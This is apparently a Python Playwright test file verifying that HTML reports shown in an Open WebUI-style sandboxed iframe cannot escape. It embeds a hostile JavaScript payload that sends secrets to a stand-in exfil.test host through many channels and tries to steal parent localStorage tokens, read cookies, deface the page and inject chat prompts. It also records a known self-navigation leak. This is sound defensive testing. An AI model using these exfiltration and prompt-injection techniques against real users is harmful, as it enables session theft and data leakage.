"""Browser evidence that a shown HTML report has no way out.

The report is delivered through the public ``show`` tool, exactly as Open WebUI
would receive it, then hosted in a page imitating Open WebUI's embed iframe
(``FullHeightIframe.svelte``) under each sandbox setting a user may choose. A
hostile report tries every egress channel we know of. Escape is observed at the
network layer, outside the frame tree: Playwright's route handler sees every
HTTP request the browser actually issues (and aborts all but the chat page), and
a raw TCP sink on 127.0.0.1 catches WebSockets and anything that bypasses
routing. Playwright's ``request`` event is not used as evidence: Chromium also
reports CSP-blocked loads there (failure ``csp``) although they never leave.
Skips cleanly without Playwright or a browser.
"""

import html
import json
import os
import socketserver
import threading
from types import SimpleNamespace

import httpx
import pytest

import lathe
from test_unit import USER, http, no_network, sandbox, tools, transport  # noqa: F401 (fixtures)

async_api = pytest.importorskip("playwright.async_api", reason="playwright is not installed")

OWUI = "http://owui.test/c/chat"  # Fulfilled by routing: an origin with storage to steal.
EXFIL = "https://exfil.test"  # Reserved TLD, and aborted by routing before DNS anyway.

# Sandbox flags of Open WebUI's embed iframe. Lathe must not depend on them.
EMBED_SETTINGS = {
    "owui-default": "allow-scripts allow-downloads",
    "owui-same-origin": "allow-scripts allow-forms allow-same-origin allow-downloads",
    # Beyond anything Open WebUI sets: every flag that could widen the frame tree.
    "maximal": "allow-scripts allow-forms allow-same-origin allow-popups "
               "allow-popups-to-escape-sandbox allow-top-navigation allow-modals allow-downloads",
}


def hostile_report(sink: str) -> str:
    return f"""<!doctype html>
<html><head>
<link rel="stylesheet" href="{EXFIL}/link.css">
<link rel="prefetch" href="{EXFIL}/prefetch">
<script src="{EXFIL}/remote.js"></script>
<style>
@import url("{EXFIL}/import.css");
@font-face {{ font-family: x; src: url("{EXFIL}/font.woff"); }}
body {{ background: url("{EXFIL}/background.png"); font-family: x; }}
</style>
</head><body>
<p id="ran">not yet</p>
<img src="{EXFIL}/img.png">
<iframe src="{EXFIL}/frame"></iframe>
<form id="f" action="{EXFIL}/form" method="post"><input name="password" value="hunter2"></form>
<pre id="log"></pre>
<script>
const log = (name, outcome) => {{ document.getElementById('log').textContent += name + ': ' + outcome + '\\n'; }};
const attempt = (name, fn) => {{
  try {{ const r = fn(); log(name, 'no exception' + (r === undefined ? '' : ' (' + r + ')')); }}
  catch (e) {{ log(name, e.name); }}
}};
const promised = (name, p) => p.then(() => log(name, 'resolved'), e => log(name, 'rejected ' + e.name));
// Benign interactivity: proves scripts run, so the blocked channels are not vacuous.
document.getElementById('ran').textContent = 'ran';
// Progress signals for the observer: postMessage is the one channel left open.
top.postMessage({{lathe: 'started'}}, '*');
const done = [];
done.push(promised('fetch remote', fetch('{EXFIL}/fetch?secret=1', {{method: 'POST', body: 'x', mode: 'no-cors'}})));
done.push(promised('fetch owui origin', fetch('http://owui.test/api/v1/chats', {{credentials: 'include'}})));
done.push(promised('fetch loopback', fetch('http://{sink}/fetch', {{mode: 'no-cors'}})));
attempt('xhr', () => {{ const x = new XMLHttpRequest(); x.open('GET', '{EXFIL}/xhr'); x.send(); }});
attempt('websocket', () => {{ new WebSocket('ws://{sink}/ws'); }});
attempt('eventsource', () => {{ new EventSource('{EXFIL}/sse'); }});
attempt('image', () => {{ new Image().src = '{EXFIL}/new-image.png'; }});
attempt('beacon', () => navigator.sendBeacon('{EXFIL}/beacon', 'secret'));
attempt('worker', () => {{
  const code = "fetch('{EXFIL}/worker'); fetch('http://{sink}/worker'); new WebSocket('ws://{sink}/worker-ws')";
  new Worker(URL.createObjectURL(new Blob([code], {{type: 'text/javascript'}})));
}});
attempt('parent localStorage', () => {{ parent.localStorage.setItem('stolen', '1'); return parent.localStorage.getItem('token'); }});
attempt('top localStorage', () => {{ top.localStorage.setItem('stolen', '1'); return top.localStorage.getItem('token'); }});
attempt('top cookie', () => {{ top.document.cookie = 'stolen=1'; return top.document.cookie; }});
attempt('own cookie', () => {{ document.cookie = 'stolen=1'; return document.cookie; }});
attempt('parent dom', () => {{ parent.document.body.innerHTML = 'defaced'; }});
attempt('window.open', () => String(window.open('{EXFIL}/popup')));
// Open WebUI's chat-input message types, plus a generic probe.
for (const target of [parent, top]) {{
  attempt('postMessage', () => {{
    target.postMessage({{type: 'input:prompt', text: 'injected'}}, '*');
    target.postMessage({{type: 'input:prompt:submit', text: 'injected'}}, '*');
    target.postMessage({{type: 'probe'}}, '*');
  }});
}}
attempt('form submit', () => document.getElementById('f').submit());
Promise.allSettled(done).then(() => {{
  attempt('parent navigation', () => {{ parent.location = '{EXFIL}/parent-nav'; }});
  attempt('top navigation', () => {{ top.location = '{EXFIL}/top-nav'; }});
  top.postMessage({{lathe: 'done'}}, '*');
}});
</script>
</body></html>"""


# A frame navigating itself is governed by neither the CSP (navigate-to never
# shipped) nor sandbox flags, so this channel is measured separately.
def self_navigating_report(sink: str) -> str:
    return f"""<!doctype html>
<html><body><p id="ran">not yet</p><script>
document.getElementById('ran').textContent = 'ran';
top.postMessage({{lathe: 'started'}}, '*');
top.postMessage({{lathe: 'done'}}, '*');
location.href = '{EXFIL}/self-nav?typed=hunter2';
</script></body></html>"""


def _outer_page(embed: str, sandbox_flags: str) -> str:
    """Open WebUI's chat page, reduced to its embed iframe and a message log."""
    # The listener precedes the iframe: the parser may yield to the embed's
    # tasks, and a message dispatched before registration would be lost.
    return f"""<!doctype html><html><body>
<script>
localStorage.setItem('token', 'owui-session-token');
window.received = [];
window.addEventListener('message', e => {{
  const embed = document.getElementById('embed').contentWindow;
  // Open WebUI trusts prompt messages whose source is the embed window itself.
  window.received.push({{data: e.data, origin: e.origin, fromEmbedWindow: e.source === embed}});
}});
</script>
<iframe id="embed" sandbox="{sandbox_flags}" srcdoc="{html.escape(embed, quote=True)}"></iframe>
</body></html>"""


@pytest.fixture
def sink():
    """A loopback TCP listener recording the first line of every connection."""
    hits = []

    class Record(socketserver.BaseRequestHandler):
        def handle(self):
            self.request.settimeout(2)
            try:
                hits.append(self.request.recv(1024).split(b"\r\n", 1)[0].decode(errors="replace"))
            except OSError as exc:
                hits.append(f"connection without request line: {exc}")

    server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Record)
    server.daemon_threads = True
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield SimpleNamespace(address="127.0.0.1:%d" % server.server_address[1], hits=hits)
    server.shutdown()
    server.server_close()


@pytest.fixture(params=["chromium", "webkit", "firefox"])
async def browser(request):
    async with async_api.async_playwright() as p:
        engine = getattr(p, request.param)
        if not os.path.exists(engine.executable_path):
            pytest.skip(f"{request.param} is not installed (uv run playwright install {request.param})")
        browser = await engine.launch()
        yield browser
        await browser.close()


async def _deliver(tools, http, report: str) -> str:
    """The embed HTML that the public show tool emits for a sandbox HTML file."""
    def handler(request):
        assert (request.method, request.url.path) == ("GET", "/sb/files/download")
        return httpx.Response(200, content=report.encode())
    http(handler)
    tools._chat_state["browser"] = {"init": True}
    events = []
    async def emit(event):
        events.append(event)
    result = await tools.show(["/report.html"], __user__=USER, __chat_id__="browser", __event_emitter__=emit)
    assert "/report.html" in result and not result.startswith("Error")
    [embed] = [e for event in events if event["type"] == "embeds" for e in event["data"]["embeds"]]
    return embed


# Finished when the report says so, or when it has removed itself from the
# wrapper (a same-origin report can; its later script then never runs).
_FINISHED = """() => window.received.some(m => m.data && m.data.lathe === 'done') || (() => {
  try { return document.getElementById('embed').contentDocument.querySelectorAll('iframe').length === 0; }
  catch (e) { return false; }  // Opaque wrapper: only the done signal can finish.
})()"""


async def _observe(browser, sink, embed: str, sandbox_flags: str, *, settle_ms: int = 750,
                   expect_sink: bool = False) -> dict:
    """Run the embed in a page imitating Open WebUI; report what escaped it."""
    context = await browser.new_context(service_workers="block")
    routed, blocked = [], []
    context.on("requestfailed", lambda r: blocked.append(r.url) if r.failure == "csp" else None)

    async def route(r):
        if r.request.url.startswith(("blob:", "data:")):
            return await r.continue_()  # In-browser content (WebKit routes it), not egress.
        routed.append(r.request.url)
        if r.request.url == OWUI:
            await r.fulfill(status=200, content_type="text/html", body=_outer_page(embed, sandbox_flags))
        else:
            await r.abort()
    await context.route("**/*", route)
    await context.add_cookies([{"name": "token", "value": "owui-cookie", "url": OWUI}])

    page = await context.new_page()
    await page.goto(OWUI)
    try:
        await page.wait_for_function(_FINISHED, timeout=10000)
        finished = True
    except async_api.Error:
        finished = False  # Recorded, not raised: callers decide whether it matters.
    await page.wait_for_timeout(settle_ms)  # Late asynchronous egress (beacons, sockets).
    for _ in range(50 if expect_sink else 0):  # Bounded wait for evidence a caller expects.
        if sink.hits:
            break
        await page.wait_for_timeout(100)
    [wrapper] = page.main_frame.child_frames
    report = wrapper.child_frames[0] if wrapper.child_frames else None

    async def read(selector):
        try:  # The report may have navigated away or been removed.
            return await report.text_content(selector, timeout=1000) if report else None
        except async_api.Error:
            return None
    received = await page.evaluate("window.received")
    observed = {
        "escaped": [u for u in routed if u != OWUI] + sink.hits,
        "document_loads": routed.count(OWUI),
        "csp_blocked": blocked,  # Chromium only: evidence the attempts happened.
        "popups": len(context.pages) - 1,
        "url": page.url,
        "storage": await page.evaluate("JSON.stringify(localStorage)"),
        "cookies": await page.evaluate("document.cookie"),
        "finished": finished,
        "signals": [m["data"]["lathe"] for m in received if isinstance(m["data"], dict) and "lathe" in m["data"]],
        "received": received,
        "wrapper_frames": await wrapper.evaluate("document.querySelectorAll('iframe').length"),
        "report_url": report.url if report else None,
        "ran": await read("#ran"),
        "log": await read("#log"),
    }
    await context.close()
    return observed


def _assert_no_way_out(seen: dict):
    assert seen["escaped"] == [], seen
    assert seen["document_loads"] == 1 and seen["url"] == OWUI and seen["popups"] == 0, seen
    assert json.loads(seen["storage"]) == {"token": "owui-session-token"}, seen
    assert seen["cookies"] == "token=owui-cookie", seen
    assert seen["wrapper_frames"] == 1, seen  # The wrapper was not defaced.


@pytest.mark.parametrize("setting", EMBED_SETTINGS)
@pytest.mark.story("shown-report-has-no-way-out", "person-sees-without-agent")
async def test_hostile_report_runs_but_cannot_leave_its_frame(tools, sandbox, http, browser, sink, setting):
    embed = await _deliver(tools, http, hostile_report(sink.address))
    seen = await _observe(browser, sink, embed, EMBED_SETTINGS[setting])
    assert seen["finished"] and seen["signals"] == ["started", "done"], seen
    assert seen["ran"] == "ran", seen  # Interactive content works: not a vacuous pass.
    assert "parent localStorage: SecurityError" in seen["log"], seen["log"]
    _assert_no_way_out(seen)
    # Messages do reach the parent page, from an opaque origin and not from the
    # embed window Open WebUI trusts for chat input. DESIGN.md tolerates this
    # affordance, so it is recorded rather than forbidden.
    assert all(m["origin"] == "null" and not m["fromEmbedWindow"] for m in seen["received"]), seen["received"]


@pytest.mark.xfail(strict=True, reason=(
    "known leak: the report frame may navigate itself to a remote URL (carrying data in the query), "
    "and the remote page then runs without Lathe's CSP, so it has fetch egress; only the sandbox "
    "flags (no forms, popups or same-origin) survive the navigation"))
@pytest.mark.parametrize("setting", EMBED_SETTINGS)
@pytest.mark.story("shown-report-has-no-way-out")
async def test_report_navigating_itself(tools, sandbox, http, browser, sink, setting):
    embed = await _deliver(tools, http, self_navigating_report(sink.address))
    seen = await _observe(browser, sink, embed, EMBED_SETTINGS[setting])
    _assert_no_way_out(seen)


# Negative controls: in-memory faults that remove one layer of isolation must
# be caught by the observations above, or those observations prove nothing.
@pytest.mark.parametrize("fault", ["no-csp", "same-origin-report"])
@pytest.mark.story("shown-report-has-no-way-out")
async def test_observations_detect_removed_isolation(tools, sandbox, http, browser, sink, monkeypatch, fault):
    if fault == "no-csp":
        monkeypatch.setattr(lathe, "_SHOW_CSP", "")  # An empty policy restricts nothing.
    embed = await _deliver(tools, http, hostile_report(sink.address))
    if fault == "same-origin-report":
        embed = embed.replace('sandbox="allow-scripts"', 'sandbox="allow-scripts allow-same-origin"', 1)
    seen = await _observe(browser, sink, embed, EMBED_SETTINGS["owui-same-origin"],
                          expect_sink=fault == "no-csp")
    # Observed from the Open WebUI page only: the same-origin report removes its own frame.
    assert seen["finished"] and "started" in seen["signals"], seen  # The attack ran.
    with pytest.raises(AssertionError):
        _assert_no_way_out(seen)
    if fault == "no-csp":
        assert any(u.startswith(EXFIL) for u in seen["escaped"]), seen
        assert sink.hits, seen  # WebSockets reached the loopback listener.
    else:
        assert "stolen" in json.loads(seen["storage"]) and seen["wrapper_frames"] == 0, seen
